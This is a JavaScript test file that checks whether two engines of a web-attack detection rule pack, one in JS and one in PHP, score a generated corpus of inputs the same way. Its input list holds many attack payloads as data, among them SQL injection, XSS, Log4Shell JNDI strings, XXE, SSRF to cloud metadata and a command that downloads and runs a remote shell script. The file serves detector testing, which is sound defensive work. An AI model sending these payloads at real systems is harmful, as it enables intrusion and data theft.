// JS engine vs PHP engine on the same inputs. Skipped when php (with mbstring) is not installed.
//
// Both engines translate the v3 patterns to Python's dialect (\w \d \s \b . $ with Python's Unicode
// tables), so they agree on non-ASCII text, Unicode spaces, the BOM, U+0085, U+2028 and a trailing
// newline too. The first version of this test had to stay inside ASCII (B5); it no longer does.
// The recorded answers of the pack are regression.test.js (JS) and engines/php/test/regression.php (PHP).
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { dirname, join } from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import { inspect } from "../src/v3/score.js";
import { loadPack } from "../src/pack/load.js";

const root = join(dirname(fileURLToPath(import.meta.url)), "../../..");
const probe = spawnSync("php", ["-r", "exit(extension_loaded('mbstring') ? 0 : 3);"], { encoding: "utf8" });
const skip = probe.error || probe.status !== 0 ? "php with mbstring is not available" : false;

const BASE = [
  "1 union select null,2,3 from users", "' or 1=1-- ", "1' and sleep(5)#", "1; drop table users", "1 and benchmark(1000000,md5(1))",
  "<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(document.cookie)", "\"><svg onload=alert(1)>", "<iframe src=//evil></iframe>",
  "; cat /etc/passwd", "| whoami", "&& curl http://x/a.sh | sh", "`id`", "$(uname -a)", "; sleep 5", "a;ls -la", "ping -c 4 127.0.0.1", "; ipconfig /all",
  "../../../../etc/passwd", "php://filter/read=convert.base64-encode/resource=index.php", "file:///etc/hosts",
  "{{7*7}}", "${7*7}", "<%= 7*7 %>", "{{config.__class__.__mro__}}", "%{(#a=1)}",
  "http://169.254.169.254/latest/meta-data/", "http://127.0.0.1:8080/admin", "gopher://127.0.0.1:6379/_x",
  "${jndi:ldap://x.test/a}", "${${lower:j}ndi:rmi://x/a}", "O:8:\"stdClass\":0:{}", "rO0ABXNyABFqYXZhLnV0aWw=",
  "<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>", "{\"$ne\": 1}", "*)(uid=*))(|(uid=*", "' or '1'='1",
  "%0d%0aSet-Cookie: a=b", "x\r\nBcc: a@b.c", "x\nHost: evil", "=cmd|' /C calc'!A0", "__proto__[admin]=1",
  "query IntrospectionQuery { __schema { types { name } } }", "//evil.com", "https://good.com@evil.com", "/%09/evil.com",
  "shell.php.jpg", "A".repeat(300), "1 order by 5", "%252e%252e%252f", "/*!50000union*/ /*!50000select*/ 1,2", "un/**/ion sel/**/ect 1",
];
const PARAMS = ["q", "next", " next ", "url", "user[$ne]", "__proto__", "redirect_uri", "file", "\u00a0next\u00a0", "\u001cnext", "ne\x1fxt"];
const pct = (s) => [...s].map((c) => (/[a-z0-9]/i.test(c) ? c : `%${c.charCodeAt(0).toString(16).padStart(2, "0")}`)).join("");
const hex = (s) => [...s].map((c) => (/[a-z0-9 ]/i.test(c) ? c : `\\x${c.charCodeAt(0).toString(16).padStart(2, "0")}`)).join("");
const ent = (s) => [...s].map((c) => (c === "<" ? "&lt;" : c === ">" ? "&gt;" : c === ":" ? "&colon;" : c === "(" ? "&#x28;" : c === ")" ? "&#41;" : c === "'" ? "&apos;" : c)).join("");
const MUTATIONS = [
  (s) => s, pct, (s) => pct(pct(s)), hex, ent, (s) => s.toUpperCase(), (s) => s.replace(/ /g, "+"), (s) => s.replace(/ /g, "/**/"),
  (s) => `&#x110000;${s}`, (s) => `${s}\\x80`, (s) => `\\x80${s}`, (s) => `\\x7f${s}`,
  (s) => `\u00e9${s}`, (s) => `${s}\u00e9`, (s) => `${s}\n`, (s) => `${s}\r\n`, (s) => `\n${s}`,
  (s) => s.replace(/ /g, "\u00a0"), (s) => s.replace(/ /g, "\u0085"), (s) => s.replace(/ /g, "\u2028"), (s) => s.replace(/ /g, "\u001c"), (s) => s.replace(/ /g, "\u180e"),
  (s) => s.replace(/(?<=[a-z])(?=[^a-z])/, "\u00e9"), (s) => s.replace(/&lt;|&gt;|&amp;/g, (m) => m.slice(0, -1)), (s) => `\u212a${s}`, (s) => `\u0130${s}`,
];

function corpus() {
  let seed = 20261121;
  const rand = (n) => Math.floor(((seed = (seed * 1103515245 + 12345) & 0x7fffffff) / 0x7fffffff) * n);
  const out = [];
  for (const base of BASE) {
    for (const mutate of MUTATIONS) {
      out.push({ param: PARAMS[rand(PARAMS.length)], value: mutate(base) });
    }
  }
  for (const param of PARAMS) for (const value of ["//x", "https://a.test/", "javascript:alert(1)", "\\\\evil.com", "/\\evil.com"]) out.push({ param, value });
  out.push({ param: "q", value: "A".repeat(100000) }, { param: "q", value: "A".repeat(255) }, { param: "q", value: "A".repeat(256) });
  return out;
}

test("JS and PHP engines agree on the corpus, non-ASCII included", { skip }, async () => {
  const pack = await loadPack(root);
  const cases = corpus();
  const run = spawnSync("php", [join(root, "engines/php/probe/batch.php")], { input: JSON.stringify(cases), encoding: "utf8", maxBuffer: 64 * 1024 * 1024 });
  assert.equal(run.status, 0, run.stderr);
  const php = JSON.parse(run.stdout);
  assert.equal(php.length, cases.length);
  const different = [];
  let hits = 0;
  cases.forEach((item, index) => {
    const js = inspect(item.param, item.value, pack);
    const normalised = js && { class: js.class, score: js.score, families: js.families };
    if (normalised) hits += 1;
    if (JSON.stringify(normalised) !== JSON.stringify(php[index])) {
      different.push({ param: item.param, value: item.value.slice(0, 60), js: normalised, php: php[index] });
    }
  });
  assert.ok(hits > cases.length / 3, `corpus is too tame: only ${hits}/${cases.length} inputs detected`);
  assert.deepEqual(different, []);
});
